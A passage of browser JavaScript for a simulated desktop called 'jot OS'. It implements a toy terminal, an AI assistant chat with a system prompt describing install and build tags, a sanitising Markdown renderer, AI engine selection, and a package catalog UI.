        '         Vault:    ' + (lastVaultInfo.verified ? 'SHA-256 Verified (' + lastVaultInfo.sha256.slice(0, 12) + '…)' : 'Ready'),
      ].join('\n');
    }
    return 'unknown command: ' + cmd + ' (try "help")';
  }

  async function runTerminalCommand(rawLine) {
    let line = String(rawLine || '').trim();
    if (!line) return '';
    // Handle output redirection: cmd > file
    let redirFile = '';
    const redirM = /^(.*?)\s*>\s*(\S+)\s*$/.exec(line);
    if (redirM) { line = redirM[1].trim(); redirFile = redirM[2].trim(); }
    // Handle simple pipe to grep: cmd | grep pattern
    const pipeParts = line.split('|').map(s => s.trim()).filter(Boolean);
    let out = await execSingleTermCmd(pipeParts[0] || '');
    for (let i = 1; i < pipeParts.length; i++) {
      const p = pipeParts[i].match(/(?:[^\s"]+|"[^"]*")+/g) || [];
      const pc = (p[0] || '').toLowerCase();
      if (pc === 'grep' && p[1]) {
        const needle = p[1].replace(/^"|"$/g, '').toLowerCase();
        out = out.split('\n').filter(l => l.toLowerCase().includes(needle)).join('\n');
      } else if (pc === 'wc') {
        const ls = out ? out.split('\n').length : 0;
        out = ls + ' lines, ' + out.length + ' bytes';
      } else if (pc === 'head') {
        out = out.split('\n').slice(0, Number(p[1]) || 8).join('\n');
      }
    }
    if (redirFile) {
      const target = vfsWrite(normPath(redirFile, termCwd), out);
      return 'wrote ' + out.length + ' B -> ' + target;
    }
    return out;
  }

  function openTerminalWindow() {
    const win = createOrFocusWindow({ id: 'terminal', appId: 'terminal', kind: 'native', title: 'Terminal', icon: '>_', w: 640, h: 410, x: 140, y: 100 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<pre id="tm-out" class="tm-out">jot OS Shell 4.15C — type "help", "neofetch", "devices", "ai scan", "top", or "vol 80".\n</pre>' +
        '<form id="tm-form" class="tm-form"><span id="tm-prompt" class="tm-prompt">jot:/home$</span><input id="tm-in" type="text" autocomplete="off" spellcheck="false" placeholder="Command (Tab completes, ↑↓ history)…"></form>';
      const out = win.bodyEl.querySelector('#tm-out'), inp = win.bodyEl.querySelector('#tm-in'), prm = win.bodyEl.querySelector('#tm-prompt');
      win.bodyEl.addEventListener('click', () => {
        const sel = window.getSelection ? window.getSelection().toString() : '';
        if (!sel) inp.focus();
      });
      inp.onkeydown = e => {
        if (e.key === 'ArrowUp' && termHistory.length) {
          e.preventDefault();
          termHistIdx = Math.max(0, termHistIdx - 1);
          inp.value = termHistory[termHistIdx] || '';
        } else if (e.key === 'ArrowDown') {
          e.preventDefault();
          termHistIdx = Math.min(termHistory.length, termHistIdx + 1);
          inp.value = termHistory[termHistIdx] || '';
        } else if (e.key === 'Tab') {
          e.preventDefault();
          const cur = inp.value.trim();
          const m = TERM_CMDS.find(c => c.startsWith(cur));
          if (m) inp.value = m + ' ';
        }
      };
      win.bodyEl.querySelector('#tm-form').onsubmit = async ev => {
        ev.preventDefault();
        const line = inp.value.trim();
        inp.value = '';
        if (!line) return;
        termHistory.push(line);
        termHistIdx = termHistory.length;
        if (line.toLowerCase() === 'clear') { out.textContent = ''; return; }
        out.textContent += '\n' + prm.textContent + ' ' + line + '\n';
        const res = await runTerminalCommand(line);
        if (res) out.textContent += res + '\n';
        prm.textContent = 'jot:' + termCwd + '$';
        out.scrollTop = out.scrollHeight;
      };
    }
    setTimeout(() => { const i = $('tm-in'); if (i) i.focus(); }, 20);
    return win;
  }

  // ---- 4. AI Assistant Chat + Linux-Style Package Manager + AI Engine Discovery --------------------------------
  const KEY_BIT_NAMES = {
    0: 'Left/A', 1: 'Right/D', 2: 'Up/W', 3: 'Down/S', 4: 'Space', 5: 'Enter',
    6: 'Z', 7: 'X', 8: '0', 9: '1', 10: '2', 11: '3', 12: '4', 13: '5', 14: '6', 15: '7', 16: '8', 17: '9',
    18: 'Backspace', 19: 'Esc',
  };

  function inferAppControls(source, fallbackDesc = '') {
    if (!source) return fallbackDesc || 'Keyboard & Mouse';
    const found = new Set();
    const re = /ui_key_(?:down|edge)\s*\([^,]+,\s*(?:[^,]+,\s*)?(\d+)\s*\)/g;
    let m;
    while ((m = re.exec(source)) !== null) {
      const k = KEY_BIT_NAMES[Number(m[1])];
      if (k) found.add(k);
    }
    if (/ui_ptr_down|ui_ptr_x|ui_button/.test(source)) found.add('Mouse/Click');
    return found.size ? Array.from(found).join(', ') : (fallbackDesc || 'Keyboard & Mouse');
  }

  function buildLiveOsContext() {
    const running = slots.filter(s => s.state > 0).map(s =>
      s.label + ' (slot #' + s.idx + ', ' + (s.state === 1 ? 'running' : 'paused') + ', controls: ' + inferAppControls(s.source) + ')'
    );
    const customApps = [];
    for (const a of appLibrary.values()) {
      if (!a.builtin) customApps.push(a.label + ' (installed custom app, controls: ' + inferAppControls(a.source) + ')');
    }
    const installedCatalog = WASM_BUILTIN.filter(b => installedPkgIds.has(b.id)).map(b => b.label + ' (' + b.desc + ')');
    const availableCatalog = WASM_BUILTIN.filter(b => !installedPkgIds.has(b.id)).map(b => b.label);
    const files = Object.keys(vfs).slice(0, 16);
    return [
      'You are the helpful, natural conversational AI assistant built into jot OS (a verified Wasm desktop OS).',
      'Reply naturally and concisely in the user\'s language (Japanese if the user writes in Japanese). Use clean Markdown when helpful. Never emit XML tool calls or <invoke> tags.',
      'Live jot OS state right now:',
      '- Running apps: ' + (running.length ? running.join('; ') : 'none'),
      '- Installed custom/AI apps: ' + (customApps.length ? customApps.join('; ') : 'none'),
      '- Installed catalog packages: ' + (installedCatalog.length ? installedCatalog.join('; ') : 'none'),
      '- Available catalog packages (installable via Packages tab): ' + (availableCatalog.join(', ') || 'all installed'),
      '- Open windows: ' + (Array.from(windows.values()).map(w => w.title).join(', ') || 'none'),
      '- Workspace files (/home): ' + (files.join(', ') || 'empty'),
      '- Theme: ' + currentTheme + ' · Active AI: ' + formatAiLabel(),
      'Built-in OS actions you can invoke directly at the end of a reply when the user asks you to build or install something:',
      '- To install an available catalog package (ids: breakout, synth, calc, music, starfighter), write a short friendly reply and put [[INSTALL_PKG: <id>]] on the last line.',
      '- To create, build, and install a new verified app or game requested by the user, write a short friendly 1-sentence confirmation and put [[BUILD_APP: <concise specification of the app/game>]] on the last line.',
      '- Only emit those tags when the user actually wants to install or build an app (never for questions like how to play or general chat).',
    ].join('\n');
  }

  function resolveSafeUrl(raw, baseRawUrl = '') {
    const s = String(raw || '').trim();
    if (!s) return '';
    if (/^https?:\/\//i.test(s)) return s;
    if (baseRawUrl && !/^(javascript|data|vbscript|file):/i.test(s)) {
      try { return new URL(s, baseRawUrl).href; } catch {}
    }
    return '';
  }

  function renderInlineMd(parent, text, opts = {}) {
    const refs = opts.refs || {};
    const onLink = opts.onLink || null;
    const baseRaw = opts.baseRawUrl || '';
    const baseLink = opts.baseLinkUrl || '';
    const re = /\[!\[([^\]]*)\]\(([^)\s]+)\)\]\(([^)\s]+)\)|!\[([^\]]*)\]\(([^)\s]+)\)|\[([^\]]+)\]\(([^)\s]+)\)|\[([^\]]+)\]\[([^\]]*)\]|`([^`]+)`|\*\*([^*]+)\*\*|\*([^*\n]+)\*/g;
    const src = String(text || '');
    let last = 0, m;
    while ((m = re.exec(src)) !== null) {
      if (m.index > last) parent.appendChild(document.createTextNode(src.slice(last, m.index)));
      if (m[2] && m[3]) {
        // Linked badge/image [![alt](img)](href)
        const imgUrl = resolveSafeUrl(m[2], baseRaw);
        const href = resolveSafeUrl(m[3], baseLink);
        const a = document.createElement('a');
        a.className = 'md-link';
        if (href) { a.href = href; a.target = '_blank'; a.rel = 'noopener noreferrer'; }
        if (href && onLink) a.onclick = ev => { ev.preventDefault(); onLink(href); };
        if (imgUrl) {
          const img = document.createElement('img');
          img.src = imgUrl; img.alt = m[1] || ''; img.loading = 'lazy';
          img.className = /badge|shield|actions\/workflows/i.test(imgUrl) ? 'md-badge' : 'md-img';
          a.appendChild(img);
        } else a.textContent = m[1] || href;
        parent.appendChild(a);
      } else if (m[5]) {
        // Standalone image ![alt](img)
        const imgUrl = resolveSafeUrl(m[5], baseRaw);
        if (imgUrl) {
          const img = document.createElement('img');
          img.src = imgUrl; img.alt = m[4] || ''; img.loading = 'lazy';
          img.className = /badge|shield|actions\/workflows/i.test(imgUrl) ? 'md-badge' : 'md-img';
          parent.appendChild(img);
        } else parent.appendChild(document.createTextNode(m[4] || ''));
      } else if (m[6] && m[7]) {
        // Standard link [label](url)
        const href = resolveSafeUrl(m[7], baseLink);
        const a = document.createElement('a');
        a.className = 'md-link';
        a.textContent = m[6];
        if (href) {
          a.href = href; a.target = '_blank'; a.rel = 'noopener noreferrer';
          if (onLink) a.onclick = ev => { ev.preventDefault(); onLink(href); };
        }
        parent.appendChild(a);
      } else if (m[8]) {
        // Reference-style link [label][id]
        const key = (m[9] || m[8]).toLowerCase();
        const href = resolveSafeUrl(refs[key] || '', baseLink);
        if (href) {
          const a = document.createElement('a');
          a.className = 'md-link'; a.textContent = m[8]; a.href = href; a.target = '_blank'; a.rel = 'noopener noreferrer';
          if (onLink) a.onclick = ev => { ev.preventDefault(); onLink(href); };
          parent.appendChild(a);
        } else parent.appendChild(document.createTextNode(m[0]));
      } else if (m[10]) {
        const c = document.createElement('code'); c.textContent = m[10]; parent.appendChild(c);
      } else if (m[11]) {
        const b = document.createElement('strong'); b.textContent = m[11]; parent.appendChild(b);
      } else if (m[12]) {
        const em = document.createElement('em'); em.textContent = m[12]; parent.appendChild(em);
      }
      last = re.lastIndex;
    }
    if (last < src.length) parent.appendChild(document.createTextNode(src.slice(last)));
  }

  function renderSafeMarkdown(text, opts = {}) {
    const frag = document.createDocumentFragment();
    const rawLines = String(text || '').replace(/\r\n/g, '\n').split('\n');
    const refs = {};
    const lines = [];
    for (const l of rawLines) {
      const rm = l.match(/^\s*\[([^\]]+)\]:\s*(\S+)/);
      if (rm) { refs[rm[1].toLowerCase()] = rm[2]; continue; }
      lines.push(l);
    }
    const mdOpts = { ...opts, refs };
    let i = 0;
    while (i < lines.length) {
      const line = lines[i];
      if (line.trim().startsWith('```')) {
        const codeLines = [];
        i++;
        while (i < lines.length && !lines[i].trim().startsWith('```')) { codeLines.push(lines[i]); i++; }
        i++;
        const pre = document.createElement('pre'); pre.className = 'chat-code';
        pre.textContent = codeLines.join('\n');
        frag.appendChild(pre);
        continue;
      }
      if (/^\s*([-*_])\1{2,}\s*$/.test(line)) {
        const hr = document.createElement('hr'); hr.className = 'md-hr';
        frag.appendChild(hr); i++; continue;
      }
      if (/^#{1,6}\s+/.test(line)) {
        const lvl = (line.match(/^#+/) || ['#'])[0].length;
        const h = document.createElement('div');
        h.className = lvl === 1 ? 'md-h1' : lvl === 2 ? 'md-h2' : 'md-h3';
        renderInlineMd(h, line.replace(/^#{1,6}\s+/, ''), mdOpts);
        frag.appendChild(h);
        i++; continue;
      }
      if (/^\s*>\s?/.test(line)) {
        const bq = document.createElement('blockquote'); bq.className = 'md-quote';
        const qLines = [];
        while (i < lines.length && /^\s*>\s?/.test(lines[i])) { qLines.push(lines[i].replace(/^\s*>\s?/, '')); i++; }
        renderInlineMd(bq, qLines.join(' '), mdOpts);
        frag.appendChild(bq); continue;
      }
      if (/^\s*[-*•]\s+/.test(line) || /^\s*\d+\.\s+/.test(line)) {
        const ordered = /^\s*\d+\.\s+/.test(line);
        const ul = document.createElement(ordered ? 'ol' : 'ul'); ul.className = 'chat-ul';
        while (i < lines.length && (ordered ? /^\s*\d+\.\s+/.test(lines[i]) : /^\s*[-*•]\s+/.test(lines[i]))) {
          const li = document.createElement('li');
          renderInlineMd(li, lines[i].replace(ordered ? /^\s*\d+\.\s+/ : /^\s*[-*•]\s+/, ''), mdOpts);
          ul.appendChild(li); i++;
        }
        frag.appendChild(ul); continue;
      }
      if (line.includes('|') && i + 1 < lines.length && /^\s*\|?\s*[-:| ]+\|[-:| ]*$/.test(lines[i + 1])) {
        const tbl = document.createElement('table'); tbl.className = 'chat-tbl';
        const parseRow = r => r.trim().replace(/^\||\|$/g, '').split('|').map(c => c.trim());
        const thead = document.createElement('thead'), trH = document.createElement('tr');
        for (const cell of parseRow(line)) { const th = document.createElement('th'); renderInlineMd(th, cell, mdOpts); trH.appendChild(th); }
        thead.appendChild(trH); tbl.appendChild(thead);
        i += 2;
        const tbody = document.createElement('tbody');
        while (i < lines.length && lines[i].includes('|') && lines[i].trim()) {
          const tr = document.createElement('tr');
          for (const cell of parseRow(lines[i])) { const td = document.createElement('td'); renderInlineMd(td, cell, mdOpts); tr.appendChild(td); }
          tbody.appendChild(tr); i++;
        }
        tbl.appendChild(tbody); frag.appendChild(tbl); continue;
      }
      if (!line.trim()) { i++; continue; }
      const p = document.createElement('p'); p.className = 'chat-p';
      renderInlineMd(p, line, mdOpts);
      frag.appendChild(p);
      i++;
    }
    return frag;
  }

  function defaultChoiceForAi(d) {
    const m = d.model || '';
    if (m === 'cli:claude') return { provider: d.provider, model: m, submodel: 'claude-opus-5-6', effort: 'high' };
    if (m === 'cli:codex') return { provider: d.provider, model: m, submodel: 'gpt-6.3-astra', effort: 'high' };
    if (m === 'cli:gemini') return { provider: d.provider, model: m, submodel: 'auto', effort: '' };
    return { provider: d.provider, model: m, submodel: '', effort: '' };
  }

  async function refreshAiDiscovery() {
    if (!sys()) return lastAiScan;
    if (aiCallInFlight) { renderAiHub(); return lastAiScan; }
    lastAiScan = await sys().scanAvailableAis();
    const firstAvail = lastAiScan.discovered.find(d => d.available && d.provider !== 'browser');
    if (firstAvail && (!activeAiChoice.model || !lastAiScan.discovered.some(d => d.model === activeAiChoice.model && d.available))) {
      activeAiChoice = defaultChoiceForAi(firstAvail);
    }
    renderAiHub();
    renderStatusBarPills();
    return lastAiScan;
  }

  function getActiveAiConfig() {
    if (activeAiChoice.model) {
      let key = '';
      try { key = sessionStorage.getItem('jot_os_byok_key_' + activeAiChoice.provider) || ''; } catch {}
      const isCli = activeAiChoice.provider === 'ollama' && activeAiChoice.model.startsWith('cli:');
      return {
        provider: activeAiChoice.provider,
        model: isCli ? activeAiChoice.model : (activeAiChoice.submodel || activeAiChoice.model),
        submodel: isCli ? (activeAiChoice.submodel || '') : '',
        effort: activeAiChoice.effort || '',
        apiKey: key,
        maxRounds: 5,
      };
    }
    return window.jotAiBridge ? window.jotAiBridge.readAiConfig() : { provider: 'ollama', model: '', submodel: '', effort: '', maxRounds: 5 };
  }

  function formatAiLabel(cfg = getActiveAiConfig()) {
    if (!cfg || !cfg.model) return 'None connected';
    const key = cfg.model.startsWith('cli:') ? cfg.model : cfg.provider;
    const list = AI_SUBMODELS[key] || [];
    const targetId = cfg.model.startsWith('cli:') ? (cfg.submodel || '') : cfg.model;
    const hit = list.find(m => m.v === targetId);
    const baseName = hit && hit.v ? hit.label : (cfg.submodel || cfg.model.replace(/^cli:/, ''));
    return cfg.effort ? (baseName + ' · ' + cfg.effort) : baseName;
  }

  async function askAiChat(question, includeHistory = true, signal = undefined) {
    const bridge = window.jotAiBridge;
    const cfg = getActiveAiConfig();
    if (signal) cfg.signal = signal;
    if (!bridge || !cfg.model) return 'No connected AI selected. Open the "⚙ AI Engines" tab to scan local AIs or enter a session API key.';
    aiCallInFlight = true;
    renderAiHub();
    try {
      const msgs = [{ role: 'system', content: buildLiveOsContext() }];
      if (includeHistory) {
        const recent = chatHistory.filter(m => (m.role === 'user' || m.role === 'assistant') && !m.typing).slice(-9);
        if (recent.length && recent[recent.length - 1].role === 'user' && recent[recent.length - 1].text === question) {
          recent.pop();
        }
        for (const m of recent.slice(-8)) msgs.push({ role: m.role, content: m.text });
      }
      msgs.push({ role: 'user', content: question });
      const reply = await bridge.callAiProvider(cfg, msgs);
      return reply.trim();
    } catch (e) {
      if (e && e.name === 'AbortError') throw e;
      return 'AI error: ' + e.message;
    } finally {
      aiCallInFlight = false;
      renderAiHub();
    }
  }

  function installPackage(pkgId, launchNow = true) {
    installedPkgIds.add(pkgId);
    recentlyInstalledId = pkgId;
    setTimeout(() => { if (recentlyInstalledId === pkgId) { recentlyInstalledId = ''; renderRail(); } }, 2200);
    renderRail();
    renderPackagesTab();
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
    notify('📦 Installed ' + pkgId, 'ok');
    if (launchNow) return openApp(pkgId);
    return Promise.resolve({ ok: true });
  }

  function uninstallPackage(pkgId) {
    const running = slots.find(s => s.state > 0 && s.appId === pkgId);
    if (running) closeSlot(running.idx);
    installedPkgIds.delete(pkgId);
    const lib = appLibrary.get(pkgId);
    if (lib && !lib.builtin) appLibrary.delete(pkgId);
    renderRail();
    renderPackagesTab();
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
    notify('Removed package ' + pkgId, '');
  }

  function syncAiModelEffortSelects() {
    const mSel = $('ai-hub-model'), mCus = $('ai-hub-model-custom'), eSel = $('ai-hub-effort');
    if (!mSel || !eSel) return;
    const key = activeAiChoice.model.startsWith('cli:') ? activeAiChoice.model : activeAiChoice.provider;
    const mList = AI_SUBMODELS[key] || [{ v: activeAiChoice.model || '', label: activeAiChoice.model || 'Default' }];
    const eList = AI_EFFORTS[key] || AI_EFFORTS.default;

    if (mSel.dataset.provKey !== key) {
      mSel.dataset.provKey = key;
      mSel.replaceChildren(
        ...mList.map(m => Object.assign(document.createElement('option'), { value: m.v, textContent: m.label })),
        Object.assign(document.createElement('option'), { value: '__custom__', textContent: 'Custom model…' }),
      );
    }
    const curSub = activeAiChoice.submodel || '';
    if (mList.some(m => m.v === curSub)) {
      if (mSel.value !== curSub) mSel.value = curSub;
      if (mCus) mCus.hidden = true;
    } else if (curSub) {
      if (mSel.value !== '__custom__') mSel.value = '__custom__';
      if (mCus) { mCus.hidden = false; if (mCus.value !== curSub) mCus.value = curSub; }
    } else {
      if (mSel.value !== mList[0].v) mSel.value = mList[0].v;
      if (mCus) mCus.hidden = true;
    }

    if (eSel.dataset.provKey !== key) {
      eSel.dataset.provKey = key;
      eSel.replaceChildren(...eList.map(e => Object.assign(document.createElement('option'), { value: e.v, textContent: e.label })));
    }
    eSel.disabled = eList.length <= 1;
    const nextEff = eList.some(e => e.v === activeAiChoice.effort) ? activeAiChoice.effort : eList[0].v;
    if (eSel.value !== nextEff) eSel.value = nextEff;
    activeAiChoice.effort = nextEff;
    if ($('ai-active-lbl')) $('ai-active-lbl').textContent = (aiCallInFlight ? '⏳ ' : 'Active: ') + formatAiLabel();
  }

  function switchAiHubTab(tab) {
    aiActiveTab = tab;
    const tabs = ['chat', 'packages', 'engines'];
    for (const t of tabs) {
      const p = $('ai-pane-' + t), b = $('ai-tab-' + t);
      if (p) p.hidden = t !== tab;
      if (b) b.classList.toggle('on', t === tab);
    }
    if (tab === 'packages') renderPackagesTab();
    if (tab === 'engines') renderAiHub();
    if (tab === 'chat') { renderChatFeed(); setTimeout(() => { const p = $('ai-win-prompt'); if (p) p.focus(); }, 10); }
  }

  function rewindAndEditChatMsg(msgId) {
    if (activeAiAbort) { try { activeAiAbort.abort(); } catch {} activeAiAbort = null; }
    const idx = chatHistory.findIndex(x => x.id === msgId);
    if (idx < 0) return;
    const text = chatHistory[idx].text || '';
    chatHistory = chatHistory.slice(0, idx);
    renderChatFeed();
    const inp = $('ai-win-prompt');
    if (inp) { inp.value = text; inp.focus(); inp.setSelectionRange(text.length, text.length); }
  }

  function fillChatMsgElement(wrap, m) {
    const roleCls = m.role === 'user' ? 'me' : m.role === 'build' ? 'build' : 'ai';
    wrap.classList.remove('me', 'ai', 'build');
    wrap.classList.add('chat-msg', roleCls);
    let head = wrap.querySelector('.chat-msg-head');
    if (!head) {
      head = document.createElement('div');
      head.className = 'chat-msg-head';
      wrap.appendChild(head);
    }
    let who = head.querySelector('.chat-who');
    if (!who) { who = document.createElement('div'); who.className = 'chat-who'; head.appendChild(who); }
    who.textContent = m.role === 'user' ? 'You' : (m.label || 'AI Assistant');
    if (m.role === 'user' && !head.querySelector('.chat-edit-btn')) {
      const eb = document.createElement('button');
      eb.type = 'button'; eb.className = 'chat-edit-btn';
      eb.textContent = '✎ Edit';
      eb.title = 'Edit and resend from this message';
      eb.onclick = () => rewindAndEditChatMsg(m.id);
      head.appendChild(eb);
    }
    let body = wrap.querySelector('.chat-body');
    if (!body) { body = document.createElement('div'); body.className = 'chat-body'; wrap.appendChild(body); }
    if (m.typing) {
      let lbl = body.querySelector('.chat-think-txt');
      if (!lbl) {
        const dots = document.createElement('span');
        dots.className = 'typing-dots';
        dots.innerHTML = '<i></i><i></i><i></i>';
        lbl = document.createElement('span');
        lbl.className = 'dim xs-note chat-think-txt';
        body.replaceChildren(dots, document.createTextNode(' '), lbl);
      }
      lbl.textContent = m.text || 'Thinking…';
    } else if (m.role === 'build') {
      let pre = body.querySelector('.chat-build-log');
      if (!pre) { pre = document.createElement('pre'); pre.className = 'chat-build-log'; body.replaceChildren(pre); }
      pre.textContent = m.text;
    } else {
      body.replaceChildren(renderSafeMarkdown(m.text));
    }
    const existingBtn = wrap.querySelector('.chat-act-btn');
    if (m.action && m.action.appId) {
      if (!existingBtn) {
        const ab = document.createElement('button');
        ab.type = 'button'; ab.className = 'primary xs chat-act-btn';
        ab.textContent = m.action.label;
        ab.onclick = () => openApp(m.action.appId);
        wrap.appendChild(ab);
      } else {
        existingBtn.textContent = m.action.label;
      }
    } else if (existingBtn) {
      existingBtn.remove();
    }
  }

  function updateChatMsgInPlace(m) {
    const feed = $('ai-chat-feed');
    if (!feed || !m || !m.id) return;
    const wrap = feed.querySelector('[data-msg-id="' + m.id + '"]');
    if (!wrap) { renderChatFeed(); return; }
    fillChatMsgElement(wrap, m);
    feed.scrollTop = feed.scrollHeight;
  }

  function renderChatFeed() {
    const feed = $('ai-chat-feed');
    if (!feed) return;
    if (!chatHistory.length) {
      feed.innerHTML =
        '<div class="chat-empty">' +
          '<div class="chat-empty-glyph">✦</div>' +
          '<b>jot OS AI Assistant</b>' +
          '<p class="dim xs-note">普段の会話や操作相談から、「テトリスを作って」「電卓を入れて」といったアプリの作成・インストールまで、このままチャットで完結できます。</p>' +
        '</div>';
      return;
    }
    const empty = feed.querySelector('.chat-empty');
    if (empty) empty.remove();
    const validIds = new Set();
    for (const m of chatHistory) {
      if (!m.id) m.id = ++chatMsgSeq;
      validIds.add(String(m.id));
      let wrap = feed.querySelector('[data-msg-id="' + m.id + '"]');
      if (!wrap) {
        wrap = document.createElement('div');
        wrap.dataset.msgId = String(m.id);
        wrap.className = 'chat-msg enter';
        wrap.addEventListener('animationend', () => wrap.classList.remove('enter'), { once: true });
        fillChatMsgElement(wrap, m);
        feed.appendChild(wrap);
      } else {
        fillChatMsgElement(wrap, m);
      }
    }
    for (const child of Array.from(feed.children)) {
      if (child.dataset && child.dataset.msgId && !validIds.has(child.dataset.msgId)) child.remove();
    }
    feed.scrollTop = feed.scrollHeight;
  }

  function detectDirectChatAction(raw) {
    const q = String(raw || '').trim();
    if (!q) return null;
    // Never hijack questions about how to play / how something works
    if (/(操作方法|使い方|どうやって|作り方|とは[？?]?$|教えて|説明して|how\s+to\s+play|what\s+is)/i.test(q)) return null;
    // Built-in catalog package install intent
    if (/(入れ|インストール|導入|追加|install|add)/i.test(q)) {
      for (const b of WASM_BUILTIN) {
        const aliases = [b.id, b.label.toLowerCase()];
        if (b.id === 'calc') aliases.push('電卓', '計算機', 'calculator');
        if (b.id === 'breakout') aliases.push('ブロック崩し', 'ブレイクアウト');
        if (b.id === 'synth') aliases.push('シンセ', 'wave synth');
        if (b.id === 'music') aliases.push('音楽', 'ミュージック', 'プレイヤー');
        if (b.id === 'starfighter') aliases.push('スターファイター', 'シューティング');
        if (aliases.some(a => q.toLowerCase().includes(a))) {
          return { kind: 'pkg', pkgId: b.id, label: b.label };
        }
      }
    }
    // Imperative custom app build intent
    if (/(作って|つくって|作成して|ビルドして|開発して|実装して|アプリ.*作|ゲーム.*作|^(build|create|make|develop)\s+(me\s+)?(a|an|the)?\s*\w)/i.test(q)) {
      return { kind: 'build', prompt: q };
    }
    return null;
  }

  function renderPackagesTab() {
    const instEl = $('pkg-installed'), catEl = $('pkg-catalog');
    if (!instEl || !catEl) return;

    const installed = [];
    for (const b of WASM_BUILTIN) {
      if (installedPkgIds.has(b.id)) installed.push({ id: b.id, label: b.label, icon: b.icon, desc: b.desc, builtin: true });
    }
    for (const a of appLibrary.values()) {
      if (!a.builtin) installed.push({ id: a.id, label: a.label, icon: a.icon || '✦', desc: 'AI-synthesized verified app (' + (a.wcet ? a.wcet.toLocaleString('en') + ' cyc' : 'JOT-WASM-CERT/1') + ')', builtin: false });
    }

    instEl.replaceChildren(...(installed.length ? installed.map(p => {
      const card = document.createElement('div');
      card.className = 'pkg-card installed';
      card.innerHTML = '<div class="pkg-top"><b>' + p.icon + ' ' + p.label + '</b><span class="ai-chip-st">● INSTALLED</span></div><div class="dim xs-note"></div><div class="pkg-btns"></div>';
      card.querySelector('.xs-note').textContent = p.desc;
      const btns = card.querySelector('.pkg-btns');
      const runB = document.createElement('button'); runB.type = 'button'; runB.className = 'primary xs'; runB.textContent = '▶ Launch';
      runB.onclick = () => openApp(p.id);
      const rmB = document.createElement('button'); rmB.type = 'button'; rmB.className = 'ghost xs'; rmB.textContent = 'Remove';
      rmB.onclick = () => uninstallPackage(p.id);
      btns.append(runB, rmB);
      return card;
    }) : [Object.assign(document.createElement('p'), { className: 'dim xs-note', textContent: 'No packages installed yet. Install from the catalog below or ask AI to build one!' })]));

    const catalog = WASM_BUILTIN.filter(b => !installedPkgIds.has(b.id));
    catEl.replaceChildren(...(catalog.length ? catalog.map(p => {
      const card = document.createElement('div');
      card.className = 'pkg-card';
      card.innerHTML = '<div class="pkg-top"><b>' + p.icon + ' ' + p.label + '</b><span class="dim xs-note">Verified</span></div><div class="dim xs-note"></div><div class="pkg-btns"></div>';
      card.querySelectorAll('.xs-note')[1].textContent = p.desc;
      const insB = document.createElement('button'); insB.type = 'button'; insB.className = 'xs'; insB.textContent = '+ Install & Launch';
      insB.onclick = () => installPackage(p.id, true);
      card.querySelector('.pkg-btns').appendChild(insB);
      return card;
    }) : [Object.assign(document.createElement('p'), { className: 'dim xs-note', textContent: 'All built-in catalog packages are installed! Ask AI in the Chat tab to build any new custom app.' })]));
  }

  function openAiHubWindow(initialTab = 'chat') {
    const win = createOrFocusWindow({ id: 'ai', appId: 'ai', kind: 'native', title: 'AI Assistant & App Packages', icon: '✦', w: 710, h: 585, x: 180, y: 24 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="ai-shell">' +
          '<div class="ai-tabs">' +
            '<button type="button" class="ai-tab on" id="ai-tab-chat">💬 Chat &amp; Build</button>' +
            '<button type="button" class="ai-tab" id="ai-tab-packages">📦 Apps &amp; Packages</button>' +
            '<button type="button" class="ai-tab" id="ai-tab-engines">⚙ AI Engines</button>' +
            '<span class="spacer"></span>' +
            '<span id="ai-active-lbl" class="dim xs-note">Active: scanning…</span>' +
          '</div>' +
          '<div id="ai-pane-chat" class="ai-pane ai-chat-pane">' +
            '<div class="ai-chat-bar">' +
              '<label>Model <select id="ai-hub-model" class="os-sel"></select></label>' +
              '<input id="ai-hub-model-custom" class="os-sel" type="text" placeholder="Custom model ID…" hidden>' +
              '<label>Effort <select id="ai-hub-effort" class="os-sel"></select></label>' +
              '<span class="spacer"></span>' +
              '<button type="button" class="ghost xs" id="ai-chat-clear">New Chat</button>' +
            '</div>' +
            '<div id="ai-chat-feed" class="ai-chat-feed"></div>' +
            '<div class="ai-chips">' +
              '<button type="button" class="xs" data-send="今入っているアプリの操作方法を教えて">操作方法を聞く</button>' +
              '<button type="button" class="xs" data-build="Pomodoro 25-minute countdown timer with Start Pause Reset" data-label="ポモドーロタイマーを作って">ポモドーロタイマーを作る</button>' +
              '<button type="button" class="xs" data-build="Pixel drawing pad with 4 color buttons and Clear" data-label="お絵描きパッドを作って">お絵描きパッドを作る</button>' +
              '<button type="button" class="xs" data-build="Retro falling blocks puzzle game with arrow keys and score" data-label="落ち物パズルゲームを作って">落ち物パズルを作る</button>' +
            '</div>' +
            '<form id="ai-win-form" class="ai-composer">' +
              '<div class="ai-resize-grip" id="ai-composer-grip" title="Drag to resize chat input"></div>' +
              '<div class="ai-composer-row">' +
                '<textarea id="ai-win-prompt" rows="2" placeholder="話しかけるだけで会話・アプリ作成・パッケージ導入ができます（Enter で送信 / Shift+Enter で改行）…"></textarea>' +
                '<button type="submit" class="primary ai-send-btn" id="ai-send-go" title="Send (Enter)"><svg viewBox="0 0 24 24" aria-hidden="true"><path d="M2.01 21 23 12 2.01 3 2 10l15 2-15 2z"/></svg><span>Send</span></button>' +
              '</div>' +
            '</form>' +
          '</div>' +
          '<div id="ai-pane-packages" class="ai-pane hub-wrap" hidden>' +
            '<div class="hub-head"><div><b>Installed Apps</b><p class="dim xs-note">Linux-style minimal base — install only what you need, or ask AI to build any new verified app.</p></div><button type="button" class="primary xs" id="pkg-go-ai">✦ Build Custom App with AI</button></div>' +
            '<div id="pkg-installed" class="ai-cards"></div>' +
            '<div class="hub-head"><div><b>Verified Package Catalog</b><p class="dim xs-note">Zero-trust formally proven Wasm apps ready for instant 1-click install.</p></div></div>' +
            '<div id="pkg-catalog" class="ai-cards"></div>' +
          '</div>' +
          '<div id="ai-pane-engines" class="ai-pane hub-wrap" hidden>' +
            '<div class="hub-head">' +
              '<div><b>Detected AI Integrations</b><p class="dim xs-note">Auto-scans Subscription CLIs (0 API key), local Ollama, Browser AI, and optional BYOK session keys.</p></div>' +
              '<button type="button" class="primary xs" id="ai-rescan">↻ Scan AIs</button>' +
            '</div>' +
            '<div id="ai-cards" class="ai-cards"></div>' +
            '<div class="hub-box">' +
              '<h3>Optional Cloud API Key (For Static GitHub Pages · Session Memory Only)</h3>' +
